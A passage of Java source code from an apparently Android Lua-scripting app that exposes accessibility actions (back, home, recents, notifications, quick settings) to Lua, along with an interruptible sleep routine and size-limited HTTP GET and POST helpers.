                return LuaValue.valueOf(LuaAccessibilityService.performBack());
            }
        });

        acc.set("home", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.performHome());
            }
        });

        acc.set("recents", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.performRecents());
            }
        });

        acc.set("notifications", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.performNotifications());
            }
        });

        acc.set("quickSettings", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.performQuickSettings());
            }
        });

        return acc;
    }

    private void sleepInterruptible(long millis) {
        if (millis <= 0) {
            return;
        }
        long deadline = System.currentTimeMillis() + millis;
        while (true) {
            if (stopRequested) {
                throw new LuaError("脚本已停止");
            }
            long remaining = deadline - System.currentTimeMillis();
            if (remaining <= 0) {
                return;
            }
            try {
                Thread.sleep(Math.min(remaining, SLEEP_SLICE_MS));
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                throw new LuaError("脚本已停止");
            }
        }
    }

    private static String httpPost(String urlString, String body, String contentType) throws IOException {
        URL url = new URL(urlString);
        HttpURLConnection connection = (HttpURLConnection) url.openConnection();
        try {
            connection.setConnectTimeout(10000);
            connection.setReadTimeout(20000);
            connection.setRequestMethod("POST");
            connection.setDoOutput(true);
            connection.setRequestProperty("Content-Type", contentType + "; charset=utf-8");
            connection.setRequestProperty("User-Agent", "LuaHot/1.0");
            byte[] bytes = body.getBytes(StandardCharsets.UTF_8);
            connection.setFixedLengthStreamingMode(bytes.length);
            try (java.io.OutputStream out = connection.getOutputStream()) {
                out.write(bytes);
            }
            int code = connection.getResponseCode();
            InputStream in = code >= 400 ? connection.getErrorStream() : connection.getInputStream();
            ByteArrayOutputStream buf = new ByteArrayOutputStream();
            if (in != null) {
                byte[] b = new byte[8192];
                int n;
                while ((n = in.read(b)) != -1) {
                    buf.write(b, 0, n);
                    if (buf.size() > MAX_HTTP_BYTES) {
                        break;
                    }
                }
                in.close();
            }
            if (code != HttpURLConnection.HTTP_OK) {
                throw new IOException("HTTP " + code + " " + new String(buf.toByteArray(), StandardCharsets.UTF_8));
            }
            return new String(buf.toByteArray(), StandardCharsets.UTF_8);
        } finally {
            connection.disconnect();
        }
    }
    private static String httpGet(String urlString) throws IOException {
        URL url = new URL(urlString);
        String protocol = url.getProtocol();
        if (!"http".equalsIgnoreCase(protocol) && !"https".equalsIgnoreCase(protocol)) {
            throw new IOException("只支持 http/https 地址");
        }
        HttpURLConnection connection = null;
        try {
            connection = (HttpURLConnection) url.openConnection();
            connection.setConnectTimeout(10000);
            connection.setReadTimeout(15000);
            connection.setInstanceFollowRedirects(true);
            connection.setRequestMethod("GET");
            connection.setRequestProperty("Cache-Control", "no-cache");
            connection.setRequestProperty("User-Agent", "LuaHot/1.0");
            int code = connection.getResponseCode();
            if (code != HttpURLConnection.HTTP_OK) {
                throw new IOException("HTTP " + code);
            }
            try (InputStream in = connection.getInputStream()) {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buffer = new byte[8192];
                int read;
                int total = 0;
                while ((read = in.read(buffer)) != -1) {
                    total += read;
                    if (total > MAX_HTTP_BYTES) {
                        throw new IOException("响应内容过大（上限 2MB）");
                    }
                    out.write(buffer, 0, read);
                }
                return new String(out.toByteArray(), StandardCharsets.UTF_8);
            }
        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }
}
